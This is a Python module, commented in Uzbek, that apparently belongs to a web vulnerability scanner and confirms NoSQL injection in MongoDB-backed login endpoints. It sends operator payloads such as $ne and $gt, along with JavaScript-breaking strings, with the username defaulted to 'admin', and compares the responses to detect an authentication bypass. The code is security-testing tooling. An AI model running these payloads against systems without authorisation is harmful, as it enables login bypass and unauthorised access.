"""NoSQL Injection (MongoDB) aniqlash va tasdiqlash — deterministik.

MongoDB/Express/pymongo ilovalarida foydalanuvchi kiritmasi obyekt (operator) sifatida
qabul qilinsa, hujumkor `$ne`, `$gt`, `$in` kabi operatorlarни yuborib so'rov mantig'ini
buzadi (masalan autentifikatsiyani chetlab o'tish). Bu modul ikki usul bilan tekshiradi:

  • operator-boolean: $ne (hammaga mos) va $eq/$in[] (hech kimga mos) javoblari farq qiladimi
  • error-based: buzilган kiritma Mongo/JS xatosini keltirib chiqaradimi

Injektsiya nuqtalari: JSON tana (`{"p":{"$ne":...}}`) va qavs-notatsiya (`p[$ne]=...`).
"""
import re
from difflib import SequenceMatcher

MONGO_ERR = re.compile(r"(MongoError|MongoServerError|mongodb|BSONError|CastError|"
                       r"\$where|E11000|unexpected token|SyntaxError|TypeError.*\$|pymongo)", re.I)
SUCCESS = re.compile(r"(welcome|dashboard|logout|token|xush kelibsiz|success|\"ok\"\s*:\s*true)", re.I)
FAIL = re.compile(r"(invalid|incorrect|not found|unauthor|denied|xato|noto'g'ri)", re.I)


def _sim(a, b):
    return SequenceMatcher(None, (a or "")[:4000], (b or "")[:4000]).ratio()


def _send(tgt, url, ep, value):
    """value — satr yoki operator-obyekt. where bo'yicha yuboradi. (body, status) qaytaradi."""
    where = ep.get("where", "json")
    param = ep.get("param", ep.get("pass", "password"))
    base = dict(ep.get("params", {}))
    method = ep.get("method", "POST").upper()
    try:
        if where == "json":
            js = dict(base)
            js[param] = value
            # login endpoint uchun ikkinchi maydon (username) ni ham qo'shamiz
            if ep.get("user") and ep["user"] not in js:
                js[ep["user"]] = ep.get("user_value", "admin")
            r, _ = tgt.send("POST", url, json=js)
        else:  # qavs-notatsiya: p[$ne]=val  (Express/PHP qs uni obyektga aylantiradi)
            data = dict(base)
            if isinstance(value, dict):
                for op, v in value.items():
                    data[f"{param}[{op}]"] = "" if v == [] else v
            else:
                data[param] = value
            if ep.get("user"):
                data[ep["user"]] = ep.get("user_value", "admin")
            r, _ = tgt.send(method if method != "GET" else "POST", url, data=data)
        return r.text, r.status_code
    except Exception:  # noqa: BLE001
        return "", 0


def verify_nosqli(tgt, url, ep):
    """Natija: {confirmed, techniques:[(nom,dalil)]}."""
    techniques = []
    base_body, base_status = _send(tgt, url, ep, "zzz_nonexistent_value")
    # 1) operator-boolean: $ne (hammaga mos) vs $eq (hech kimga mos)
    ne_body, ne_status = _send(tgt, url, ep, {"$ne": "zzz_nonexistent_value"})
    eq_body, eq_status = _send(tgt, url, ep, {"$eq": "zzz_nonexistent_value"})
    if ne_status and eq_status and _sim(ne_body, eq_body) < 0.9:
        # $ne obyekt sifatida talqin qilindi -> javob o'zgardi
        bypass = SUCCESS.search(ne_body) and not SUCCESS.search(eq_body)
        techniques.append(("operator-injection ($ne vs $eq)",
                           f"$ne va $eq javoblari farqli (o'xshashlik={_sim(ne_body, eq_body):.2f})"
                           + (" — autentifikatsiya chetlab o'tildi" if bypass else "")))
    # 2) $gt bilan ham tekshirish (ba'zi kontekstlarda)
    if not techniques:
        gt_body, gt_status = _send(tgt, url, ep, {"$gt": ""})
        if gt_status and _sim(gt_body, base_body) < 0.9 and SUCCESS.search(gt_body):
            techniques.append(("operator-injection ($gt)", "$gt:'' operatori javobni o'zgartirdi"))
    # 3) error-based
    for payload in ['"\'{;', "');return true;//", "{\"$gt\":\"\"}"]:
        eb, es = _send(tgt, url, ep, payload)
        if MONGO_ERR.search(eb) and not MONGO_ERR.search(base_body):
            techniques.append(("error-based", f"Mongo/JS xatosi: {MONGO_ERR.search(eb).group(0)[:40]}"))
            break
    return {"confirmed": len(techniques) > 0, "techniques": techniques, "count": len(techniques)}
